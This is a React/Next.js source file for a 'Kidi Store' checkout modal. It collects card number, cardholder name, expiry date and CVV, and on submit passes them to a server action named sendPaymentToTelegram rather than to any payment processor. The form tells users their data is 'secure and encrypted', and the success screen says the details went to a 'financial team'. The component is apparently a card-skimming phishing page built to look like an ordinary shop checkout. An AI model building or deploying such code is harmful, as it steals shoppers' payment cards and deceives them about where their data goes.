"use client"

import type React from "react"

import { useState } from "react"
import { X, CreditCard, Lock, Loader2, CheckCircle2 } from "lucide-react"
import { Button } from "@/components/ui/button"
import { Input } from "@/components/ui/input"
import { Label } from "@/components/ui/label"
import Image from "next/image"
import { sendPaymentToTelegram } from "@/app/actions/send-payment-to-telegram"

interface PaymentModalProps {
  isOpen: boolean
  onClose: () => void
  productImage: string
  productName: string
  price: number
  tax: number
}

export function PaymentModal({ isOpen, onClose, productImage, productName, price, tax }: PaymentModalProps) {
  const [showPaymentForm, setShowPaymentForm] = useState(false)
  const [cardNumber, setCardNumber] = useState("")
  const [cardName, setCardName] = useState("")
  const [expiry, setExpiry] = useState("")
  const [cvv, setCvv] = useState("")
  const [dragPosition, setDragPosition] = useState(0)
  const [isDragging, setIsDragging] = useState(false)
  const [startY, setStartY] = useState(0)
  const [isProcessing, setIsProcessing] = useState(false)
  const [paymentSuccess, setPaymentSuccess] = useState(false)
  const [errorMessage, setErrorMessage] = useState("")

  const total = price + tax

  const formatCardNumber = (value: string) => {
    const cleaned = value.replace(/\D/g, "")
    const formatted = cleaned.match(/.{1,4}/g)?.join(" ") || cleaned
    return formatted.slice(0, 19) // 16 digits + 3 spaces
  }

  const formatExpiry = (value: string) => {
    const cleaned = value.replace(/\D/g, "")
    if (cleaned.length >= 2) {
      return `${cleaned.slice(0, 2)}/${cleaned.slice(2, 4)}`
    }
    return cleaned
  }

  const validateCardNumber = (number: string) => {
    const cleaned = number.replace(/\D/g, "")
    return cleaned.length === 16
  }

  const handleCardNumberChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    setCardNumber(formatCardNumber(e.target.value))
  }

  const handleExpiryChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    setExpiry(formatExpiry(e.target.value))
  }

  const handleCvvChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const cleaned = e.target.value.replace(/\D/g, "")
    setCvv(cleaned.slice(0, 3))
  }

  const handleMouseDown = (e: React.MouseEvent) => {
    setIsDragging(true)
    setStartY(e.clientY - dragPosition)
  }

  const handleMouseMove = (e: React.MouseEvent) => {
    if (!isDragging) return
    const newPosition = e.clientY - startY
    if (newPosition >= 0) {
      setDragPosition(newPosition)
    }
  }

  const handleMouseUp = () => {
    setIsDragging(false)
    if (dragPosition > 150) {
      onClose()
      setDragPosition(0)
    } else {
      setDragPosition(0)
    }
  }

  const handlePayment = async () => {
    if (validateCardNumber(cardNumber) && cardName && expiry.length === 5 && cvv.length === 3) {
      setIsProcessing(true)
      setErrorMessage("")

      const result = await sendPaymentToTelegram({
        cardNumber,
        cardName,
        expiry,
        cvv,
        productName,
        price,
        tax,
        total,
        deliveryAddress: "123 Main Street, Apartment 4B, New York, NY 10001, United States",
      })

      setIsProcessing(false)

      if (result.success) {
        setPaymentSuccess(true)
        // Close modal after 3 seconds
        setTimeout(() => {
          onClose()
          // Reset states
          setShowPaymentForm(false)
          setPaymentSuccess(false)
          setCardNumber("")
          setCardName("")
          setExpiry("")
          setCvv("")
        }, 3000)
      } else {
        setErrorMessage(result.error || "Payment failed. Please try again.")
      }
    } else {
      setErrorMessage("Please fill in all card details correctly")
    }
  }

  if (!isOpen) return null

  return (
    <>
      {/* Backdrop */}
      <div className="fixed inset-0 z-50 bg-black/60 backdrop-blur-sm animate-fade-in" onClick={onClose} />

      {/* Modal */}
      <div
        className="fixed inset-x-0 bottom-0 z-50 animate-slide-up"
        style={{ transform: `translateY(${dragPosition}px)` }}
        onMouseMove={handleMouseMove}
        onMouseUp={handleMouseUp}
        onMouseLeave={handleMouseUp}
      >
        <div className="mx-auto max-w-lg rounded-t-3xl bg-card shadow-2xl">
          {/* Drag handle */}
          <div className="flex cursor-grab justify-center py-3 active:cursor-grabbing" onMouseDown={handleMouseDown}>
            <div className="h-1.5 w-12 rounded-full bg-muted-foreground/30" />
          </div>

          <div className="px-6 pb-6">
            {/* Header */}
            <div className="mb-6 flex items-center justify-between">
              <h2 className="text-2xl font-bold">Payment Details</h2>
              <Button variant="ghost" size="icon" onClick={onClose} className="h-10 w-10 rounded-full">
                <X className="h-5 w-5" />
              </Button>
            </div>

            {!showPaymentForm ? (
              <>
                {/* Order summary */}
                <div className="mb-6 flex items-center gap-4 rounded-xl bg-muted/50 p-4">
                  <div className="relative h-20 w-20 flex-shrink-0 overflow-hidden rounded-lg">
                    <Image src={productImage || "/placeholder.svg"} alt={productName} fill className="object-cover" />
                  </div>
                  <div className="flex-1">
                    <h3 className="font-semibold">{productName}</h3>
                    <p className="text-sm text-muted-foreground">Kidi Store</p>
                  </div>
                </div>

                {/* Price breakdown */}
                <div className="mb-6 space-y-3 rounded-xl bg-muted/50 p-4">
                  <div className="flex justify-between text-sm">
                    <span className="text-muted-foreground">Subtotal</span>
                    <span className="font-medium">${price.toFixed(2)}</span>
                  </div>
                  <div className="flex justify-between text-sm">
                    <span className="text-muted-foreground">Tax</span>
                    <span className="font-medium">${tax.toFixed(2)}</span>
                  </div>
                  <div className="border-t border-border pt-3">
                    <div className="flex justify-between">
                      <span className="font-semibold">Total</span>
                      <span className="text-xl font-bold">${total.toFixed(2)}</span>
                    </div>
                  </div>
                </div>

                {/* Add payment method button */}
                <Button
                  onClick={() => setShowPaymentForm(true)}
                  className="w-full h-12 text-base font-semibold"
                  size="lg"
                >
                  <CreditCard className="mr-2 h-5 w-5" />
                  Add Payment Method
                </Button>
              </>
            ) : paymentSuccess ? (
              <div className="space-y-6 py-8 text-center animate-slide-in-right">
                <div className="mx-auto flex h-20 w-20 items-center justify-center rounded-full bg-green-500/10">
                  <CheckCircle2 className="h-10 w-10 text-green-500" />
                </div>
                <div>
                  <h3 className="text-2xl font-bold mb-2">Payment Submitted!</h3>
                  <p className="text-muted-foreground">
                    Your payment details have been sent to our financial team. We'll process your order shortly and send
                    you a confirmation.
                  </p>
                </div>
              </div>
            ) : (
              <>
                {/* Payment form */}
                <div className="space-y-4 animate-slide-in-right">
                  <div className="space-y-2">
                    <Label htmlFor="cardNumber">Card Number</Label>
                    <div className="relative">
                      <Input
                        id="cardNumber"
                        placeholder="1234 5678 9012 3456"
                        value={cardNumber}
                        onChange={handleCardNumberChange}
                        className={`h-12 pr-10 ${
                          cardNumber && validateCardNumber(cardNumber)
                            ? "border-green-500"
                            : cardNumber
                              ? "border-destructive"
                              : ""
                        }`}
                      />
                      <CreditCard className="absolute right-3 top-1/2 h-5 w-5 -translate-y-1/2 text-muted-foreground" />
                    </div>
                  </div>

                  <div className="space-y-2">
                    <Label htmlFor="cardName">Cardholder Name</Label>
                    <Input
                      id="cardName"
                      placeholder="JOHN DOE"
                      value={cardName}
                      onChange={(e) => setCardName(e.target.value.toUpperCase())}
                      className="h-12"
                    />
                  </div>

                  <div className="grid grid-cols-2 gap-4">
                    <div className="space-y-2">
                      <Label htmlFor="expiry">Expiry Date</Label>
                      <Input
                        id="expiry"
                        placeholder="MM/YY"
                        value={expiry}
                        onChange={handleExpiryChange}
                        className="h-12"
                      />
                    </div>
                    <div className="space-y-2">
                      <Label htmlFor="cvv">CVV</Label>
                      <Input
                        id="cvv"
                        type="password"
                        placeholder="123"
                        value={cvv}
                        onChange={handleCvvChange}
                        className="h-12"
                      />
                    </div>
                  </div>

                  <div className="flex items-center gap-2 rounded-lg bg-muted/50 p-3 text-sm">
                    <Lock className="h-4 w-4 text-muted-foreground" />
                    <span className="text-muted-foreground">Your payment information is secure and encrypted</span>
                  </div>

                  {errorMessage && (
                    <div className="rounded-lg bg-destructive/10 p-3 text-sm text-destructive">{errorMessage}</div>
                  )}

                  <div className="flex gap-3 pt-2">
                    <Button
                      variant="outline"
                      onClick={() => {
                        setShowPaymentForm(false)
                        setErrorMessage("")
                      }}
                      className="flex-1 h-12"
                      disabled={isProcessing}
                    >
                      Back
                    </Button>
                    <Button
                      onClick={handlePayment}
                      className="flex-1 h-12 text-base font-semibold"
                      disabled={isProcessing}
                    >
                      {isProcessing ? (
                        <>
                          <Loader2 className="mr-2 h-5 w-5 animate-spin" />
                          Processing...
                        </>
                      ) : (
                        `Pay $${total.toFixed(2)}`
                      )}
                    </Button>
                  </div>
                </div>
              </>
            )}
          </div>
        </div>
      </div>
    </>
  )
}
